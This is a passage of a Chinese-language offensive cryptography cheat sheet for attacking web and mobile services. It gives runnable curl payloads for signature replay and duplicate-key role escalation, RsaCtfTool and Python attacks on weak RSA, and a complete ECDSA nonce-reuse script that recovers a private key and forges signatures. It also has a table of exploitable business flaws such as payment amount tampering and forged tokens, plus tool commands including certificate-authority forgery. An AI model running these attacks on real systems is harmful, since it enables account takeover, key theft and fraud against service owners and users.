curl -s "http://[target]/api/act" -H "Content-Type: application/json" -d '{"uid":2,"sig":"[SIG_OF_UID_1]"}'       # 跨消息重放
curl -s "http://[target]/api/act" -H "Content-Type: application/json" -d '{"uid":1,"role":"user","role":"admin"}' # 重复键
openssl req -x509 -newkey rsa:2048 -nodes -keyout sp.key -out sp.crt -days 30 -subj "/CN=[host]"                  # 同 CN 自签
```
**判据**
- A 的签名配 B 的 body 返回 200 → 签名不绑定消息，任意改业务字段。
- `"role":"user","role":"admin"` 时验签取前者、业务取后者（或反之）→ 解析器差异；同 CN 自签替换后客户端不报 → 链未 pin，转 §3.5。
- `alg` 白名单缺失另一落点：`ES256` 签名被 `RS256` 验证器接受后直接判通过（长度不同但部分库不报错）。

## 六、非对称

### 6.1 RSA 的常见实现错误
**原理**
- 小指数广播（Håstad）：同一 `m` 以 `e=3` 加密给 3 个模数，CRT 合出 `m³` 后开三次方即明文。
- 共模（Common Modulus）：两把公钥共用 `n` 而 `e1,e2` 互素，`a·e1+b·e2=1` 用扩展欧几里得直接解 `m`。
- Wiener / Boneh-Durfee：`d < n^0.25`（或 0.292）时用连分数/格约化直接恢复 `d`。
```bash
git clone https://github.com/RsaCtfTool/RsaCtfTool && cd RsaCtfTool && pip install -r requirements.txt
python3 RsaCtfTool.py --createpub -n [N] -e 3 > key.pub
python3 RsaCtfTool.py --publickey key.pub --private                              # 自动挑攻击
python3 RsaCtfTool.py --publickey key.pub --attack wiener --private ; python3 RsaCtfTool.py --publickey key.pub --attack boneh_durfee --private
python3 RsaCtfTool.py --publickey key.pub --attack factordb --private
python3 RsaCtfTool.py --publickey key.pub --attack commonfactor --uncipherfile c.bin ; python3 RsaCtfTool.py --publickey key.pub --attack smallq --private
python3 RsaCtfTool.py --publickey key.pub --attack all --private --timeout 600
python3 -c "from sympy.ntheory.modular import crt; from sympy import gcdex; from gmpy2 import iroot; m3,_=crt([n1,n2,n3],[c1,c2,c3]); print(int(iroot(m3,3)[0]).to_bytes(256,'big'))"
python3 -c "from sympy import gcdex; g,s1,s2=gcdex(e1,e2); print((pow(c1,s1,n1)*pow(c2,s2,n1)%n1).to_bytes(256,'big'))"
```
**判据**
- 同一明文出现多份密文（广播/群发/多接收方）、`e` 小（3/5/17）、模数乘积 > `m^e` → Håstad 成立。
- 两把公钥 `n` 相同、`e` 不同且 `gcd(e1,e2)=1` → 共模，一次扩展欧几里得解出；`--attack all` 10 分钟出私钥 → 模数结构坏（小 `d`、小 `q`、共因子、Fermat 邻近素数）。

### 6.2 ECDSA 的 nonce 重用
**原理**
- `s = k⁻¹(z + r·d) mod n`；同一 `k` 签两条消息则 `r` 相同，两式相减解 `k = (z1-z2)/(s1-s2)`，再 `d = (s1·k - z1)/r`。
- 私钥恢复后对任意消息签名，接口侧与链上完全等同持有者。
- nonce 偏差（低位泄漏、格约化 HNP）比完全重用更隐蔽，`k` 的 4 bit 偏置即可用 fpylll 恢复。
```python
import hashlib
from ecdsa import SigningKey, NIST256p
from ecdsa.util import sigdecode_der
n = NIST256p.order
z = lambda m: int.from_bytes(hashlib.sha256(m).digest(), "big")
r, s1 = sigdecode_der(open("sig1.der", "rb").read(), n)
_, s2 = sigdecode_der(open("sig2.der", "rb").read(), n)
z1, z2 = z(b"[MSG1]"), z(b"[MSG2]")
k = (z1 - z2) * pow(s1 - s2, -1, n) % n
d = (s1 * k - z1) * pow(r, -1, n) % n                       # r 相同才可打
sk = SigningKey.from_secret_exponent(d, curve=NIST256p, hashfunc=hashlib.sha256)
assert sk.verifying_key.to_string().hex() == "[KNOWN_PUB_HEX]"
print(sk.to_pem().decode(), sk.sign_deterministic(b"[FORGED_MSG]", hashfunc=hashlib.sha256).hex())
# 批量找重复 r：curl -s ".../api/sign?m=[MSG]" | jq -r .sig | base64 -d | openssl asn1parse
```
**判据**
- 两条不同消息的签名 `r` 相等 → nonce 重用，一次运算出私钥；50 条样本里 `r` 出现任意一组重复 → 设备 RNG 坏（嵌入式、智能卡、硬件钱包固件高发）。
- 恢复的 `d` 推出的公钥与已知公钥一致 → 计算正确，可离线签任意消息，链上等同持有者。

### 6.3 密钥长度不足与因子分解现实门槛
**原理**
- RSA 强度 = 模数分解难度：512 位可解、768 位已解（RSA-768，2009）、1024 位在国家级资源面前边缘、2048 位为当前底线。
- 现实门槛不只看位数：共享素数、小因子、Fermat 邻近素数、弱 DH 参数都能绕开位数直接破。
- 曲线侧看群阶与实现：160/192 位曲线已破，P-256 以上安全；ECC 私钥短但 P-256 强度等价 RSA-3072。
```bash
openssl x509 -in cert.pem -noout -text | grep -E "Public-Key|Signature Algorithm|Not After"
openssl rsa -pubin -in key.pub -text -noout | head -3 ; ssh-keygen -lf ~/.ssh/id_rsa.pub
nmap -p 443 --script ssl-dh-params [host] | grep -E "DH key size|curve"
./testssl.sh --quiet -E https://[host] | grep -E "secp160|secp192|EXP"
python3 RsaCtfTool.py --publickey key.pub --attack factordb --private ; yafu "factor([N])" ; cado-nfs.py [N]
```
**判据**
- `Public-Key: (1024 bit)` 或更低 → 视为可破，交 `yafu`/`cado-nfs`/FactorDB 排队；512 位单机小时级。
- `DH key size: 512/1024 bits` 且为常见素数 → LOGJAM 预计算库直接命中（§3.1）；曲线 `secp160r1`/`prime192v1` 或套件带 `EXP` → 离散对数单机可完成。

## 七、实战场景对照

### 7.1 常见业务里的密码学缺陷清单
| 场景 | 缺陷形态 | 攻击 | 一条判据 |
| --- | --- | --- | --- |
| 注册/激活链接 | token = `base64(uid)` / `md5(email)` | 直接构造 | 改 uid 后链接仍有效 |
| 注册验证码 | 6 位数字 + 无失败计数 | 爆破 | 1 万次内命中 |
| 登录参数 | `password=md5(pw)` 或 `AES(pw, 硬编码key)` | 前端复算 / 提 key | 前端 JS 算出同值 |
| 记住我 cookie | 裸 base64 `uid|ts` / CBC 可翻位 | 改 uid / 翻位 | Cookie 改动后仍是本人 |
| 密码重置 | token 时间戳/自增 | 枚举 | 相邻 token 差值恒定 |
| 支付金额 | 金额进签名但可重复键 / 科学计数 | 参数污染 | `amount=1&amount=1000` 生效 |
| 支付回调 | 只验签名不验金额与订单号 | 改单号重放 | 回调重放两次都成功 |
| 文件分享 | 分享链接 = `md5(path)` / 自增 id | 枚举 + 碰撞 | 改 id 拿到他人文件 |
| API 签名 | `sign = md5(params+secret)` 无时间戳/nonce | 重放 + 长度扩展 | 5 分钟后同一请求仍通 |
| API 签名 | 只签部分参数（`sign` 不含 `amount`） | 加参数 | 加业务关键参数不影响验签 |
| 小程序/webview | 请求体 AES 加密，key 在 bundle | 提 key 后伪造 | 本地解密成功 |
| 移动端登录 | 响应含 `token` 但无设备绑定 | 跨设备复用 | 换设备仍 200 |
| 邀请码/优惠码 | 顺序生成 / `mt_rand` | 预测 | 预测下一个码可用 |
| License/离线凭证 | 签名校验在客户端 | patch + 伪造 | 改本地校验后任意 license 通过 |

### 7.2 每个场景的嗅探点
| 观察位 | 抓什么 | 指向 |
| --- | --- | --- |
| Cookie 长度 | 16 的整数倍 + base64；多块等长同前缀 → ECB | §1.1 |
| Cookie 结构 | 两段 base64（32/48/64）可拆 → `IV|CT` 拼接 | §1.3 / §1.4 |
| URL 参数 | `?c=` `?data=` `?token=` `?enc=` 后跟 base64/hex | §1.2 |
| 响应差异 | 解密失败与业务失败的状态码、文案、耗时 | §1.3 oracle |
| `Content-Encoding` | 有 `gzip`/`br` + 参数反射 + 页面含 token | §3.2 BREACH |
| `Server` / `X-Powered-By` | 老版本 nginx/apache/tomcat → 默认含 SSLv3/EXPORT | §3.1 |
| TLS 握手 | `Compression: DEFLATE`、`TLS 1.0`、`SSLv3`、`EXP` 套件 | §3.1 / §3.2 |
| 签名字段 | `sign`/`sig`/`hash`/`_s` 与参数平级，长度 32/40/64 hex | §2.1 / §5.3 |
| 签名字段 | `sign` 不含全部参数、无 `timestamp`/`nonce` | §7.1 重放 |
| JWT | `Authorization: Bearer eyJ...`，头部 `alg` 与 `kid` | §5.1 |
| 前端 bundle | `CryptoJS.AES.encrypt`、`JSEncrypt`、`sm2/sm4`、`window._key` | §4.2 |
| 移动端抓包 | `sign=` 时间戳同秒、`nonce` 递增 | §4.1 |
| 终端信任库 | 非公有 CA、`issuer` 为公司名 | §3.5 |
| 时间字段 | 响应 `Date` 与 token 内时间差为整秒且恒定 | §4.1 时间戳种子 |

## 八、工具清单

| 工具 | 安装 | 高频子命令 | 用途 |
| --- | --- | --- | --- |
| padbuster | `git clone https://github.com/AonCyberLabs/PadBuster` | `perl padBuster.pl URL CT 16 -cookies "k=v" -encoding 0 -error "..."` | Padding Oracle 解密/加密 |
| hashpump | `apt install hashpump` | `hashpump -s SIG -d DATA -a APPEND -k KEYLEN [-b]` | MD5/SHA1/SHA256 长度扩展 |
| hash_extender | `git clone https://github.com/iagox86/hash_extender` | `--data -s -a -f md5 --secret-min 1 --secret-max 32` | 长度未知时枚举扩展 |
| testssl.sh | `git clone https://github.com/drwetter/testssl.sh` | `--quiet -p -U [--severity LOW] [--jsonfile out.json]` | 协议/套件/POODLE/FREAK/LOGJAM/CRIME |
| sslyze | `pip install sslyze` | `python3 -m sslyze host:443 --json_out s.json` | 套件枚举、压缩、证书链 |
| RsaCtfTool | `git clone https://github.com/RsaCtfTool/RsaCtfTool` | `--publickey k.pub --attack wiener/hastad/commonfactor --private` | RSA 弱点一把梭 |
| hashcat | `apt install hashcat` | `-m [模式] -a 0/1/3 ... -O -w 4`、`-b` 基准、`--show` | 弱哈希、JWT(16500)、PBKDF2(10900) |
| jwt_tool | `git clone https://github.com/ticarpi/jwt_tool` | `-X a/k/s`、`-C -d`、`-I -hc kid -hv` | JWT 六类攻击 |
| CyberChef | 本地 `CyberChef_v10*.html` 或 `docker run -p 8080:80 mpepping/cyberchef` | `From Base64` → `XOR`/`AES Decrypt`/`To Hex` 链式 | 快速解码与试解 |
| certipy | `pip install certipy-ad` | `ca -backup` / `forge -ca-pfx` | 企业 CA 伪造证书 |
| randcrack / php_mt_seed | `pip install randcrack` / `git clone openwall/php_mt_seed` | `rc.submit()` / `./php_mt_seed [out]` | 弱随机数预测 |
| openssl | 系统自带 | 见下方命令块 | 加解密、握手、证书、HMAC 对照 |

```bash
openssl enc -aes-128-cbc -K [HEXKEY] -iv [HEXIV] -in p.txt -out c.bin                  # 加密
openssl enc -d -aes-256-cbc -K [HEXKEY] -iv [HEXIV] -in c.bin -nopad | xxd             # 解密
openssl enc -aes-128-ecb -K [HEXKEY] -nopad -in p.txt | xxd -p                         # ECB 对照
openssl s_client -connect [host]:443 -servername [host] -showcerts </dev/null
openssl s_client -connect [host]:443 -cipher EXPORT -tls1 </dev/null                   # FREAK 探测
openssl s_client -connect [host]:443 </dev/null 2>/dev/null | grep -i compression       # CRIME 前置
openssl x509 -in cert.pem -noout -text | grep -E "Public-Key|Not After|DNS:"
openssl verify -CAfile corp-root.crt mitm.crt                                          # 链校验
openssl x509 -req -in x.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out x.crt -days 30 -sha256
openssl dgst -md5 -mac HMAC -macopt key:[K] file                                       # 标准 HMAC 对照
openssl rsautl -decrypt -inkey priv.pem -in c.bin                                      # 小指数直接开
openssl asn1parse -in sig.der -inform DER                                              # DER 拆 r,s
openssl kdf -keylen 32 -kdfopt digest:SHA256 -kdfopt pass:[P] -kdfopt salt:[S] -kdfopt iter:10000 PBKDF2
```
